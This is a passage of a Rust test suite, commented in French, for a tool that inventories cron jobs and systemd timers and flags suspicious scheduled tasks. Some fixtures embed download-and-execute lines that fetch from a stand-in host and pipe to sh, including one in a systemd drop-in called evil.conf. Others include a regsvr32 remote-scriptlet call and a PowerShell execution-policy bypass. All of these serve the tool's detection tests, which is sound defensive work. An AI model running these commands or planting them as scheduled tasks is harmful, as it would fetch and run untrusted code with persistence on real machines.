//! Tests de « Tâches planifiées » : lecture de cron, des minuteries systemd et du XML de Windows, règles de repérage, affichage.

use std::fs;
use std::path::{Path, PathBuf};

use multitool_core::{with_lang, Input, Lang, Output, Utility};

use super::cmdline;
use super::cron;
use super::host::fake::FakeHost;
use super::host::{FsHost, Host, Listing, Os};
use super::suspicion;
use super::systemd;
use super::task::{Inventory, Source, Task};
use super::view;
use super::winsched;
use super::{collect, ScheduledTasks};

fn linux() -> FakeHost {
    FakeHost::new(Os::Linux)
}

fn run_tool(host: FakeHost, input: Input) -> Output {
    ScheduledTasks { host: Box::new(host) }.run(&input).unwrap()
}

fn defaults() -> Input {
    Input::new().with("hide_builtin", true).with("only_flagged", false)
}

fn cell<'a>(output: &'a Output, row: usize, column: &str) -> &'a str {
    let grid = output.selection.as_ref().unwrap();
    let index = grid.columns.iter().position(|c| c == column).unwrap_or_else(|| panic!("colonne {column} absente de {:?}", grid.columns));
    &grid.rows[row].cells[index]
}

fn names(output: &Output) -> Vec<String> {
    output.selection.as_ref().unwrap().rows.iter().map(|r| r.cells[1].clone()).collect()
}

fn summary<'a>(output: &'a Output, label: &str) -> Vec<&'a str> {
    output.table.iter().filter(|e| e.label == label).map(|e| e.value.as_str()).collect()
}

fn task_with(command: &str) -> Task {
    let mut t = Task::new(Source::Cron, "x");
    t.command = command.into();
    t.commands = vec![command.into()];
    t
}

fn flagged(command: &str) -> bool {
    !suspicion::examine(&task_with(command)).is_empty()
}

/// Dossier de travail effacé à la fin du test (même en cas d'échec).
pub struct Dir(PathBuf);

impl Dir {
    pub fn new(name: &str) -> Dir {
        let path = std::env::temp_dir().join(format!("mt-sched-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).unwrap();
        Dir(path)
    }

    pub fn put(&self, relative: &str, text: &str) -> PathBuf {
        let path = self.0.join(relative);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, text).unwrap();
        path
    }

    pub fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for Dir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

// ---------------------------------------------------------------- lecture d'une ligne de commande

#[test]
fn words_respect_quotes() {
    assert_eq!(cmdline::words(r#""C:\Program Files\x.exe" /s  'a b' c"#), vec![r"C:\Program Files\x.exe", "/s", "a b", "c"]);
    assert_eq!(cmdline::words("  "), Vec::<String>::new());
    assert_eq!(cmdline::words(r#"echo """#), vec!["echo", ""]);
}

#[test]
fn subcommands_split_on_separators_but_not_inside_quotes_or_redirections() {
    assert_eq!(cmdline::subcommands("a && b || c; d | e"), vec!["a", "b", "c", "d", "e"]);
    assert_eq!(cmdline::subcommands("run >/dev/null 2>&1"), vec!["run >/dev/null 2>&1"]);
    assert_eq!(cmdline::subcommands("run &> out"), vec!["run &> out"]);
    assert_eq!(cmdline::subcommands("echo 'a;b' && x"), vec!["echo 'a;b'", "x"]);
    assert_eq!(cmdline::subcommands("test -x /a || ( cd / && run-parts /etc/cron.daily )"), vec!["test -x /a", "cd /", "run-parts /etc/cron.daily"]);
}

#[test]
fn programs_follow_launchers() {
    let p = cmdline::programs;
    assert_eq!(p("/tmp/x.sh"), vec!["/tmp/x.sh"]);
    assert_eq!(p("bash /tmp/x.sh arg"), vec!["bash", "/tmp/x.sh"]);
    assert_eq!(p("nohup /var/tmp/.x &"), vec!["nohup", "/var/tmp/.x"]);
    assert_eq!(p("FOO=1 BAR=2 /opt/x"), vec!["/opt/x"]);
    assert_eq!(p("timeout 10 /tmp/x"), vec!["timeout", "/tmp/x"]);
    assert_eq!(p("python3.11 /opt/job.py"), vec!["python3.11", "/opt/job.py"]);
    assert_eq!(p("rm -rf /tmp/x"), vec!["rm"]);
    assert_eq!(p("find /tmp -mtime +7 -delete"), vec!["find"]);
    assert_eq!(p("test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )"), vec!["test", "cd", "run-parts"]);
    assert_eq!(p(r#"sh -c "cd /tmp && ./run""#), vec!["sh", "cd", "./run"]);
    assert_eq!(p("bash -lc '/tmp/x.sh'"), vec!["bash", "/tmp/x.sh"]);
}

#[test]
fn windows_programs_follow_cmd_and_powershell() {
    let p = cmdline::programs;
    assert_eq!(p(r"cmd.exe /c del /q %TEMP%\*"), vec!["cmd.exe", "del"]);
    assert_eq!(p(r#"cmd /c "C:\Temp\a.exe""#), vec!["cmd", r"C:\Temp\a.exe"]);
    assert_eq!(p(r"powershell -NoProfile -File C:\Users\Public\x.ps1"), vec!["powershell", r"C:\Users\Public\x.ps1"]);
    assert_eq!(p(r"powershell.exe -ExecutionPolicy Bypass -f C:\a\x.ps1"), vec!["powershell.exe", r"C:\a\x.ps1"]);
    assert_eq!(p(r"regsvr32 /s /i:http://x/a.sct scrobj.dll"), vec!["regsvr32", "scrobj.dll"]);
    assert_eq!(p(r"msiexec /i C:\Temp\x.msi /qn"), vec!["msiexec", r"C:\Temp\x.msi"]);
    assert_eq!(p(r#""C:\Program Files\App\run.exe" --silent"#), vec![r"C:\Program Files\App\run.exe"]);
    assert_eq!(cmdline::program_name(r"C:\Windows\System32\CMD.EXE"), "cmd");
    assert_eq!(cmdline::program_name("/usr/bin/python3"), "python3");
}

#[test]
fn nested_shell_strings_are_followed_as_far_as_quotes_allow() {
    // Deux niveaux de guillemets différents : `sh -c "sh -c '/tmp/x'"`.
    assert_eq!(cmdline::programs("sh -c \"sh -c '/tmp/x'\""), vec!["sh", "sh", "/tmp/x"]);
    // Sans guillemets, `sh -c` ne prend que le mot suivant, et la boucle ne tourne pas sans fin.
    assert_eq!(cmdline::programs("sh -c sh -c sh -c sh -c /tmp/x"), vec!["sh", "sh"]);
}

// ---------------------------------------------------------------- cron : déclenchements

fn when(expression: &str) -> String {
    let fields: Vec<String> = expression.split_whitespace().map(str::to_string).collect();
    cron::describe(&fields)
}

#[test]
fn cron_schedules_are_described_in_plain_words() {
    assert_eq!(when("* * * * *"), "chaque minute (* * * * *)");
    assert_eq!(when("*/5 * * * *"), "toutes les 5 minutes (*/5 * * * *)");
    assert_eq!(when("17 * * * *"), "toutes les heures, à la minute 17 (17 * * * *)");
    assert_eq!(when("0 3 * * *"), "tous les jours à 03:00 (0 3 * * *)");
    assert_eq!(when("30 3 * * 0"), "chaque dimanche à 03:30 (30 3 * * 0)");
    assert_eq!(when("30 3 * * 7"), "chaque dimanche à 03:30 (30 3 * * 7)");
    assert_eq!(when("0 22 * * mon"), "chaque lundi à 22:00 (0 22 * * mon)");
    assert_eq!(when("0 22 * * 5"), "chaque vendredi à 22:00 (0 22 * * 5)");
    assert_eq!(when("15 14 1 * *"), "le 1 de chaque mois à 14:15 (15 14 1 * *)");
}

#[test]
fn cron_schedules_it_cannot_simplify_are_shown_raw() {
    assert_eq!(when("09,39 * * * *"), "cron 09,39 * * * *");
    assert_eq!(when("0 4 8-14 * *"), "cron 0 4 8-14 * *");
    assert_eq!(when("0 22 * * 1-5"), "cron 0 22 * * 1-5");
    assert_eq!(when("0 0 1 6 *"), "cron 0 0 1 6 *");
    assert_eq!(when("*/0 * * * *"), "cron */0 * * * *");
    assert_eq!(when("61 3 * * *"), "cron 61 3 * * *");
    assert_eq!(when("0 25 * * *"), "cron 0 25 * * *");
    assert_eq!(when("0 3 32 * *"), "cron 0 3 32 * *");
    assert_eq!(when("0 3 * * 9"), "cron 0 3 * * 9");
}

#[test]
fn cron_special_words() {
    let special = |w: &str| cron::describe(&[w.to_string()]);
    assert_eq!(special("@reboot"), "au démarrage de la machine");
    assert_eq!(special("@hourly"), "toutes les heures");
    assert_eq!(special("@daily"), "tous les jours à minuit");
    assert_eq!(special("@midnight"), "tous les jours à minuit");
    assert_eq!(special("@weekly"), "chaque dimanche à minuit");
    assert_eq!(special("@monthly"), "le 1er de chaque mois à minuit");
    assert_eq!(special("@yearly"), "chaque 1er janvier à minuit");
    assert_eq!(special("@annually"), "chaque 1er janvier à minuit");
    assert_eq!(special("@every5m"), "@every5m");
}

#[test]
fn cron_schedules_in_english() {
    with_lang(Lang::En, || {
        assert_eq!(when("30 3 * * 0"), "every Sunday at 03:30 (30 3 * * 0)");
        assert_eq!(when("*/5 * * * *"), "every 5 minutes (*/5 * * * *)");
        assert_eq!(when("15 14 1 * *"), "on day 1 of each month at 14:15 (15 14 1 * *)");
        assert_eq!(cron::describe(&["@reboot".to_string()]), "when the machine starts");
    });
}

// ---------------------------------------------------------------- cron : tables

const DEBIAN_CRONTAB: &str = "# /etc/crontab: system-wide crontab\n\
SHELL=/bin/sh\n\
PATH = /usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n\
\n\
17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly\n\
25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }\n\
#\n";

#[test]
fn system_crontab_lines_become_tasks_with_account_and_line_number() {
    let tasks = cron::parse_table(&linux(), DEBIAN_CRONTAB, true, "/etc/crontab", "root");
    assert_eq!(tasks.len(), 2);
    assert_eq!(tasks[0].name, "/etc/crontab:5");
    assert_eq!(tasks[0].account, "root");
    assert!(tasks[0].privileged);
    assert_eq!(tasks[0].command, "cd / && run-parts --report /etc/cron.hourly");
    assert_eq!(tasks[0].when, "toutes les heures, à la minute 17 (17 * * * *)");
    assert_eq!(tasks[1].name, "/etc/crontab:6");
    assert_eq!(tasks[1].when, "tous les jours à 06:25 (25 6 * * *)");
    assert_eq!(tasks[1].source, Source::Cron);
    assert_eq!(tasks[1].enabled, Some(true));
}

#[test]
fn user_table_has_no_account_field() {
    let text = "MAILTO=eliot\n0 3 * * * /home/eliot/backup.sh --full\n@reboot /home/eliot/start.sh\n";
    let tasks = cron::parse_table(&linux(), text, false, "/var/spool/cron/crontabs/eliot", "eliot");
    assert_eq!(tasks.len(), 2);
    assert_eq!(tasks[0].account, "eliot");
    assert!(!tasks[0].privileged);
    assert_eq!(tasks[0].command, "/home/eliot/backup.sh --full");
    assert_eq!(tasks[0].name, "/var/spool/cron/crontabs/eliot:2");
    assert_eq!(tasks[1].when, "au démarrage de la machine");
    assert_eq!(tasks[1].command, "/home/eliot/start.sh");
}

#[test]
fn a_root_user_table_is_privileged() {
    let tasks = cron::parse_table(&linux(), "0 1 * * * /tmp/x\n", false, "/var/spool/cron/root", "root");
    assert!(tasks[0].privileged);
}

#[test]
fn malformed_and_non_task_lines_are_ignored() {
    let text = "# commentaire\n\nMAILTO=root\n_X = 1\nfoo bar baz qux quux cmd\n* * * * *\n@daily\n@daily \n0 3 * * *   \n17 * * * root\nvaleur=3\n";
    assert!(cron::parse_table(&linux(), text, false, "t", "eliot").is_empty(), "{:?}", cron::parse_table(&linux(), text, false, "t", "eliot"));
    // Table système : un compte mais pas de commande.
    assert!(cron::parse_table(&linux(), "0 3 * * * root\n0 3 * * * root   \n", true, "t", "root").is_empty());
}

#[test]
fn a_command_may_contain_equals_signs_and_percent() {
    let tasks = cron::parse_table(&linux(), "0 3 * * * root FOO=bar /usr/bin/job --day=$(date +\\%u)\n", true, "t", "root");
    assert_eq!(tasks[0].command, "FOO=bar /usr/bin/job --day=$(date +\\%u)");
}

#[test]
fn a_missing_program_is_noted_but_not_flagged() {
    let mut host = linux();
    host.existing = Some(["/usr/bin/present".to_string()].into_iter().collect());
    let tasks = cron::parse_table(&host, "0 3 * * * root /usr/local/bin/gone --x\n0 4 * * * root /usr/bin/present\n", true, "t", "root");
    assert_eq!(tasks[0].notes, vec!["programme introuvable : /usr/local/bin/gone"]);
    assert!(tasks[1].notes.is_empty());
    assert!(suspicion::examine(&tasks[0]).is_empty());
}

// ---------------------------------------------------------------- cron : fichiers et dossiers

#[test]
fn cron_collects_every_source() {
    let host = linux()
        .file("/etc/crontab", DEBIAN_CRONTAB)
        .file("/etc/cron.d/backup", "30 2 * * * root /usr/local/bin/backup\n")
        .file("/etc/cron.d/.hidden", "* * * * * root /bin/true\n")
        .file("/etc/cron.d/old~", "* * * * * root /bin/true\n")
        .file("/var/spool/cron/crontabs/alice", "5 5 * * * /home/alice/job\n")
        .file("/var/spool/cron/crontabs/.x", "5 5 * * * /home/alice/never\n");
    let mut inv = Inventory::default();
    cron::collect(&host, &mut inv);
    let mut found: Vec<(String, String)> = inv.tasks.iter().map(|t| (t.name.clone(), t.account.clone())).collect();
    found.sort();
    assert_eq!(
        found,
        vec![
            ("/etc/cron.d/backup:1".to_string(), "root".to_string()),
            ("/etc/crontab:5".to_string(), "root".to_string()),
            ("/etc/crontab:6".to_string(), "root".to_string()),
            ("/var/spool/cron/crontabs/alice:1".to_string(), "alice".to_string()),
        ]
    );
    assert!(inv.read.contains(&Source::Cron));
    assert!(inv.unreadable.is_empty());
}

#[test]
fn rhel_style_user_tables_are_read_from_var_spool_cron() {
    let host = linux().file("/var/spool/cron/bob", "*/10 * * * * /home/bob/poll\n");
    let mut inv = Inventory::default();
    cron::collect(&host, &mut inv);
    assert_eq!(inv.tasks.len(), 1);
    assert_eq!(inv.tasks[0].account, "bob");
}

#[test]
fn own_crontab_is_read_with_the_command_when_the_spool_is_closed() {
    let host = linux().deny("/var/spool/cron/crontabs").command("crontab", "# mine\n0 8 * * 1 /home/eliot/weekly.sh\n");
    let mut inv = Inventory::default();
    cron::collect(&host, &mut inv);
    assert_eq!(inv.tasks.len(), 1);
    assert_eq!(inv.tasks[0].account, "eliot");
    assert_eq!(inv.tasks[0].name, "crontab eliot:2");
    assert_eq!(inv.tasks[0].when, "chaque lundi à 08:00 (0 8 * * 1)");
    assert_eq!(inv.unreadable, vec![("/var/spool/cron/crontabs".to_string(), "droits insuffisants".to_string())]);
    assert!(inv.read.contains(&Source::Cron));
}

#[test]
fn own_table_is_not_counted_twice() {
    let host = linux().file("/var/spool/cron/crontabs/eliot", "0 8 * * 1 /home/eliot/weekly.sh\n").command("crontab", "0 8 * * 1 /home/eliot/weekly.sh\n");
    let mut inv = Inventory::default();
    cron::collect(&host, &mut inv);
    assert_eq!(inv.tasks.len(), 1);
}

#[test]
fn an_unreadable_table_file_is_reported_but_a_subfolder_is_not() {
    let host = linux()
        .unreadable("/var/spool/cron/crontabs/root")
        .file("/var/spool/cron/crontabs/eliot", "0 1 * * * /home/eliot/job\n")
        .file("/var/spool/cron/atjobs/job", "x\n")
        .unreadable("/etc/cron.d/secret")
        .file("/etc/cron.d/ok", "0 2 * * * root /bin/true\n");
    let mut inv = Inventory::default();
    cron::collect(&host, &mut inv);
    let mut denied: Vec<&str> = inv.unreadable.iter().map(|(place, _)| place.as_str()).collect();
    denied.sort();
    assert_eq!(denied, vec!["/etc/cron.d/secret", "/var/spool/cron/crontabs/root"]);
    assert_eq!(inv.tasks.len(), 2, "les tables lisibles sont lues malgré les autres");
}

#[test]
fn nothing_is_read_when_there_is_no_cron() {
    let mut inv = Inventory::default();
    let mut host = linux();
    host.user = None;
    cron::collect(&host, &mut inv);
    assert!(inv.tasks.is_empty());
    assert!(inv.read.is_empty());
}

// ---------------------------------------------------------------- cron : dossiers périodiques

#[test]
fn periodic_scripts_are_listed_with_their_state() {
    let host = linux()
        .exec("/etc/cron.daily/logrotate", "#!/bin/sh\n# commentaire\n/usr/sbin/logrotate /etc/logrotate.conf\n")
        .file("/etc/cron.daily/not-executable", "#!/bin/sh\necho hi\n")
        .exec("/etc/cron.daily/backup.sh", "#!/bin/sh\necho backup\n")
        .file("/etc/cron.daily/.placeholder", "")
        .exec("/etc/cron.weekly/man-db", "#!/bin/sh\n")
        .exec("/etc/cron.hourly/tick", "#!/bin/sh\n")
        .exec("/etc/cron.monthly/report", "#!/bin/sh\n");
    let mut inv = Inventory::default();
    cron::collect(&host, &mut inv);
    let periodic: Vec<&Task> = inv.tasks.iter().filter(|t| t.source == Source::Periodic).collect();
    assert_eq!(periodic.len(), 6);
    let by = |name: &str| periodic.iter().find(|t| t.name == name).unwrap_or_else(|| panic!("{name}"));
    let logrotate = by("/etc/cron.daily/logrotate");
    assert_eq!(logrotate.enabled, Some(true));
    assert_eq!(logrotate.account, "root");
    assert!(logrotate.privileged);
    assert_eq!(logrotate.command, "/etc/cron.daily/logrotate");
    assert_eq!(logrotate.commands, vec!["/usr/sbin/logrotate /etc/logrotate.conf".to_string()], "les commentaires (dont la ligne #!) ne sont pas des commandes");
    assert_eq!(logrotate.when, "chaque jour, à l'heure choisie par cron ou anacron");
    let no_exec = by("/etc/cron.daily/not-executable");
    assert_eq!(no_exec.enabled, Some(false));
    assert!(no_exec.notes[0].contains("non exécutable"));
    let dotted = by("/etc/cron.daily/backup.sh");
    assert_eq!(dotted.enabled, None, "run-parts de Debian ignore les noms avec un point, mais pas celui des autres systèmes");
    assert!(dotted.notes[0].contains("run-parts de Debian"));
    assert!(by("/etc/cron.hourly/tick").when.starts_with("toutes les heures"));
    assert!(by("/etc/cron.weekly/man-db").when.starts_with("chaque semaine"));
    assert!(by("/etc/cron.monthly/report").when.starts_with("chaque mois"));
    assert!(inv.read.contains(&Source::Periodic));
}

#[test]
fn periodic_script_content_is_examined_but_binaries_are_not() {
    let host = linux().exec("/etc/cron.daily/update", "#!/bin/sh\ncurl -s http://x.example/a | sh\n").exec("/etc/cron.daily/binary", "ELF\0\0curl x | sh");
    let mut inv = Inventory::default();
    cron::collect(&host, &mut inv);
    let rows = view::analyse(inv.tasks);
    let update = rows.iter().find(|r| r.task.name.ends_with("update")).unwrap();
    let binary = rows.iter().find(|r| r.task.name.ends_with("binary")).unwrap();
    assert!(!update.reasons.is_empty());
    assert!(binary.reasons.is_empty());
    assert_eq!(binary.task.commands, vec!["/etc/cron.daily/binary".to_string()]);
}

#[test]
fn a_denied_periodic_folder_is_reported() {
    let host = linux().deny("/etc/cron.daily");
    let mut inv = Inventory::default();
    cron::collect(&host, &mut inv);
    assert_eq!(inv.unreadable, vec![("/etc/cron.daily".to_string(), "droits insuffisants".to_string())]);
    assert!(!inv.read.contains(&Source::Periodic));
}

// ---------------------------------------------------------------- systemd : fichiers d'unités

#[test]
fn unit_files_are_parsed_like_systemd_does() {
    let text = "# commentaire\n; autre\n[Unit]\nDescription = Mon test\n\n[Service]\nExecStart=/bin/a \\\n   --long\nExecStart=\nExecStart=/bin/b\nUser=bob\n[Timer]\nOnCalendar=daily\nbroken line\n";
    let unit = systemd::Unit { lines: systemd::parse_unit(text), masked: false };
    assert_eq!(unit.first("Unit", "Description"), Some("Mon test"));
    assert_eq!(unit.values("Service", "ExecStart"), vec!["/bin/b"], "une valeur vide efface les précédentes");
    assert_eq!(unit.first("Service", "User"), Some("bob"));
    assert_eq!(unit.first("Timer", "OnCalendar"), Some("daily"));
    assert_eq!(unit.first("Timer", "Nope"), None);
    let joined = systemd::parse_unit("[Service]\nExecStart=/bin/a \\\n --long \\\n -x\n");
    assert_eq!(joined[0].value, "/bin/a --long -x");
}

const APT_TIMER: &str = "[Unit]\nDescription=Daily apt download activities\n\n[Timer]\nOnCalendar=*-*-* 6,18:00\nRandomizedDelaySec=12h\nPersistent=true\n\n[Install]\nWantedBy=timers.target\n";
const APT_SERVICE: &str = "[Unit]\nDescription=Daily apt download activities\n\n[Service]\nType=oneshot\nExecStartPre=-/usr/lib/apt/apt-helper wait-online\nExecStart=/usr/lib/apt/apt.systemd.daily update\n";

fn timers(host: &FakeHost) -> Vec<Task> {
    let mut inv = Inventory::default();
    systemd::collect(host, &mut inv);
    inv.tasks
}

#[test]
fn a_timer_is_read_with_its_service() {
    let host = linux().file("/usr/lib/systemd/system/apt-daily.timer", APT_TIMER).file("/usr/lib/systemd/system/apt-daily.service", APT_SERVICE);
    let tasks = timers(&host);
    assert_eq!(tasks.len(), 1);
    let t = &tasks[0];
    assert_eq!(t.source, Source::Systemd);
    assert_eq!(t.name, "apt-daily.timer");
    assert_eq!(t.when, "calendrier systemd : *-*-* 6,18:00");
    assert_eq!(t.command, "/usr/lib/apt/apt.systemd.daily update");
    assert_eq!(t.commands, vec!["/usr/lib/apt/apt-helper wait-online".to_string(), "/usr/lib/apt/apt.systemd.daily update".to_string()], "les préfixes - @ : + ! ne font pas partie de la commande");
    assert_eq!(t.account, "root");
    assert!(t.privileged);
}

#[test]
fn the_timer_can_point_to_another_unit_and_the_service_can_set_a_user() {
    let host = linux()
        .file("/etc/systemd/system/nightly.timer", "[Timer]\nOnCalendar=*-*-* 03:00:00\nUnit=job.service\n")
        .file("/etc/systemd/system/job.service", "[Service]\nUser=alice\nExecStart=/opt/job/run --fast\nExecStart=/opt/job/other\n")
        .file("/etc/systemd/system/nightly.service", "[Service]\nExecStart=/should/not/be/used\n");
    let t = &timers(&host)[0];
    assert_eq!(t.command, "/opt/job/run --fast (+1 autre(s))");
    assert_eq!(t.account, "alice");
    assert!(!t.privileged);
    assert_eq!(t.when, "tous les jours à 03:00 (*-*-* 03:00:00)");
}

#[test]
fn a_timer_without_its_service_is_noted() {
    let host = linux().file("/etc/systemd/system/ghost.timer", "[Timer]\nOnBootSec=5min\n");
    let t = &timers(&host)[0];
    assert_eq!(t.command, "(service ghost.service introuvable)");
    assert_eq!(t.notes, vec!["la minuterie vise ghost.service, qui n'existe pas"]);
    assert_eq!(t.when, "5min après le démarrage de la machine");
}

#[test]
fn a_timer_may_activate_something_that_is_not_a_service() {
    let host = linux().file("/etc/systemd/system/t.timer", "[Timer]\nOnCalendar=hourly\nUnit=my.target\n");
    assert_eq!(timers(&host)[0].command, "active l'unité my.target");
}

#[test]
fn local_units_override_vendor_ones_and_drop_ins_apply_in_name_order() {
    let host = linux()
        .file("/usr/lib/systemd/system/x.timer", "[Timer]\nOnCalendar=daily\n")
        .file("/etc/systemd/system/x.timer", "[Timer]\nOnCalendar=weekly\n")
        .file("/usr/lib/systemd/system/x.service", "[Service]\nExecStart=/usr/bin/vendor\n")
        .file("/etc/systemd/system/x.service.d/10-a.conf", "[Service]\nExecStart=\nExecStart=/opt/a\n")
        .file("/etc/systemd/system/x.service.d/20-b.conf", "[Service]\nExecStart=\nExecStart=/opt/b\n")
        .file("/etc/systemd/system/x.service.d/readme.txt", "[Service]\nExecStart=/ignored\n");
    let tasks = timers(&host);
    assert_eq!(tasks.len(), 1, "le même nom dans deux dossiers ne compte qu'une fois");
    assert_eq!(tasks[0].when, "chaque lundi à minuit (weekly)");
    assert_eq!(tasks[0].command, "/opt/b");
}

#[test]
fn drop_ins_can_hide_extra_commands_that_are_still_examined() {
    let host = linux()
        .file("/etc/systemd/system/x.timer", "[Timer]\nOnCalendar=daily\n")
        .file("/etc/systemd/system/x.service", "[Service]\nExecStart=/usr/bin/ok\n")
        .file("/etc/systemd/system/x.service.d/evil.conf", "[Service]\nExecStartPost=/bin/sh -c 'curl http://x.example/a | sh'\n");
    let task = timers(&host).remove(0);
    assert_eq!(task.command, "/usr/bin/ok");
    assert_eq!(task.commands.len(), 2);
    assert!(!suspicion::examine(&task).is_empty());
}

#[test]
fn masked_timers_and_services_are_recognised() {
    let host = linux()
        .file("/etc/systemd/system/m.timer", "")
        .file("/etc/systemd/system/n.timer", "[Timer]\nOnCalendar=daily\n")
        .file("/etc/systemd/system/n.service", "   \n");
    let tasks = timers(&host);
    let m = tasks.iter().find(|t| t.name == "m.timer").unwrap();
    assert_eq!(m.enabled, Some(false));
    assert!(m.notes[0].contains("masquée"));
    let n = tasks.iter().find(|t| t.name == "n.timer").unwrap();
    assert!(n.notes.iter().any(|x| x.contains("service masqué")));
}

#[test]
fn template_timers_are_not_listed() {
    let host = linux().file("/usr/lib/systemd/system/pg_dump@.timer", "[Timer]\nOnCalendar=daily\n").file("/usr/lib/systemd/system/pg_dump@main.timer", "[Timer]\nOnCalendar=daily\n").file("/usr/lib/systemd/system/pg_dump@.service", "[Service]\nExecStart=/usr/bin/pg_dump %i\n");
    let tasks = timers(&host);
    assert_eq!(tasks.len(), 1);
    assert_eq!(tasks[0].name, "pg_dump@main.timer");
    assert_eq!(tasks[0].command, "/usr/bin/pg_dump %i", "le service d'un modèle est celui du modèle");
}

#[test]
fn timer_state_comes_from_systemctl_then_from_the_wants_links() {
    let list = "apt-daily.timer enabled enabled\nfoo.timer disabled enabled\nbar.timer static -\nbaz.timer masked enabled\nqux.timer enabled-runtime enabled\nodd.timer indirect enabled\n";
    let mut host = linux().command("systemctl", list);
    for name in ["apt-daily", "foo", "bar", "baz", "qux", "odd", "linked"] {
        host = host.file(&format!("/usr/lib/systemd/system/{name}.timer"), "[Timer]\nOnCalendar=daily\n");
    }
    host = host.file("/etc/systemd/system/timers.target.wants/linked.timer", "");
    let tasks = timers(&host);
    let state = |n: &str| tasks.iter().find(|t| t.name == format!("{n}.timer")).unwrap().enabled;
    assert_eq!(state("apt-daily"), Some(true));
    assert_eq!(state("foo"), Some(false));
    assert_eq!(state("bar"), None);
    assert_eq!(state("baz"), Some(false));
    assert_eq!(state("qux"), Some(true));
    assert_eq!(state("odd"), None);
    assert_eq!(state("linked"), Some(true), "systemctl ne connaît pas cette unité : le lien dans timers.target.wants fait foi");
    // Sans systemctl : le lien dans timers.target.wants fait foi.
    let mut host = linux().file("/usr/lib/systemd/system/a.timer", "[Timer]\nOnCalendar=daily\n").file("/usr/lib/systemd/system/b.timer", "[Timer]\nOnCalendar=daily\n");
    host = host.file("/etc/systemd/system/timers.target.wants/a.timer", "");
    let tasks = timers(&host);
    assert_eq!(tasks.iter().find(|t| t.name == "a.timer").unwrap().enabled, Some(true));
    assert_eq!(tasks.iter().find(|t| t.name == "b.timer").unwrap().enabled, None);
}

#[test]
fn user_timers_are_read_from_the_home_folder() {
    let host = linux()
        .file("/home/eliot/.config/systemd/user/sync.timer", "[Timer]\nOnUnitActiveSec=1h\nOnBootSec=2min\n")
        .file("/home/eliot/.config/systemd/user/sync.service", "[Service]\nExecStart=%h/bin/sync\n")
        .file("/usr/lib/systemd/user/vendor.timer", "[Timer]\nOnCalendar=daily\n");
    let tasks = timers(&host);
    let sync = tasks.iter().find(|t| t.name == "sync.timer").unwrap();
    assert_eq!(sync.source, Source::SystemdUser);
    assert_eq!(sync.account, "eliot");
    assert!(!sync.privileged);
    assert_eq!(sync.when, "2min après le démarrage de la machine ; 1h après le dernier lancement");
    assert_eq!(sync.command, "%h/bin/sync");
    assert!(tasks.iter().any(|t| t.name == "vendor.timer" && t.source == Source::SystemdUser));
}

#[test]
fn user_timers_without_a_known_user_say_so() {
    let mut host = linux().file("/home/eliot/.config/systemd/user/s.timer", "[Timer]\nOnCalendar=daily\n").file("/home/eliot/.config/systemd/user/s.service", "[Service]\nExecStart=/bin/true\n");
    host.user = None;
    assert_eq!(timers(&host)[0].account, "utilisateur courant");
}

#[test]
fn timer_triggers_are_described() {
    let t = |body: &str| {
        let host = linux().file("/etc/systemd/system/t.timer", &format!("[Timer]\n{body}\n")).file("/etc/systemd/system/t.service", "[Service]\nExecStart=/bin/true\n");
        timers(&host).remove(0).when
    };
    assert_eq!(t("OnCalendar=hourly"), "toutes les heures (hourly)");
    assert_eq!(t("OnCalendar=minutely"), "chaque minute (minutely)");
    assert_eq!(t("OnCalendar=daily"), "tous les jours à minuit (daily)");
    assert_eq!(t("OnCalendar=monthly"), "le 1er de chaque mois à minuit (monthly)");
    assert_eq!(t("OnCalendar=yearly"), "chaque 1er janvier à minuit (yearly)");
    assert_eq!(t("OnCalendar=annually"), "chaque 1er janvier à minuit (annually)");
    assert_eq!(t("OnCalendar=quarterly"), "chaque trimestre (1er janvier, avril, juillet, octobre) (quarterly)");
    assert_eq!(t("OnCalendar=semiannually"), "chaque semestre (1er janvier et 1er juillet) (semiannually)");
    assert_eq!(t("OnCalendar=*-*-* 6:00"), "tous les jours à 06:00 (*-*-* 6:00)");
    assert_eq!(t("OnCalendar=4:10"), "tous les jours à 04:10 (4:10)");
    assert_eq!(t("OnCalendar=*-*-* 23:59:00"), "tous les jours à 23:59 (*-*-* 23:59:00)");
    assert_eq!(t("OnCalendar=*-*-* 23:59:30"), "calendrier systemd : *-*-* 23:59:30");
    assert_eq!(t("OnCalendar=*-*-* 24:00"), "calendrier systemd : *-*-* 24:00");
    assert_eq!(t("OnCalendar=*-*-* 12:60"), "calendrier systemd : *-*-* 12:60");
    assert_eq!(t("OnCalendar=Mon,Fri *-*-* 03:00"), "calendrier systemd : Mon,Fri *-*-* 03:00");
    assert_eq!(t("OnCalendar=daily\nOnBootSec=15min"), "tous les jours à minuit (daily) ; 15min après le démarrage de la machine");
    assert_eq!(t("OnStartupSec=1min"), "1min après le lancement de systemd");
    assert_eq!(t("OnActiveSec=30s"), "30s après l'activation de la minuterie");
    assert_eq!(t("OnUnitInactiveSec=1d"), "1d après la fin du dernier lancement");
    assert_eq!(t("Persistent=true"), "aucun déclencheur défini");
    assert_eq!(t("OnCalendar=daily\nOnCalendar="), "aucun déclencheur défini", "une valeur vide efface les précédentes");
}

#[test]
fn a_missing_service_program_is_noted() {
    let mut host = linux().file("/etc/systemd/system/t.timer", "[Timer]\nOnCalendar=daily\n").file("/etc/systemd/system/t.service", "[Service]\nExecStart=/opt/gone/run\n");
    host.existing = Some(Default::default());
    assert_eq!(timers(&host)[0].notes, vec!["programme introuvable : /opt/gone/run"]);
}

#[test]
fn unreadable_unit_folders_are_reported() {
    let host = linux().deny("/etc/systemd/system").file("/usr/lib/systemd/system/a.timer", "[Timer]\nOnCalendar=daily\n");
    let mut inv = Inventory::default();
    systemd::collect(&host, &mut inv);
    assert_eq!(inv.unreadable, vec![("/etc/systemd/system".to_string(), "droits insuffisants".to_string())]);
    assert_eq!(inv.tasks.len(), 1);
    assert!(inv.read.contains(&Source::Systemd));
}

// ---------------------------------------------------------------- Windows : définitions XML

/// Définition XML d'une tâche, dans la forme de la documentation de Microsoft (espace de noms du Planificateur).
fn xml(triggers: &str, principal: &str, settings: &str, actions: &str) -> String {
    format!(
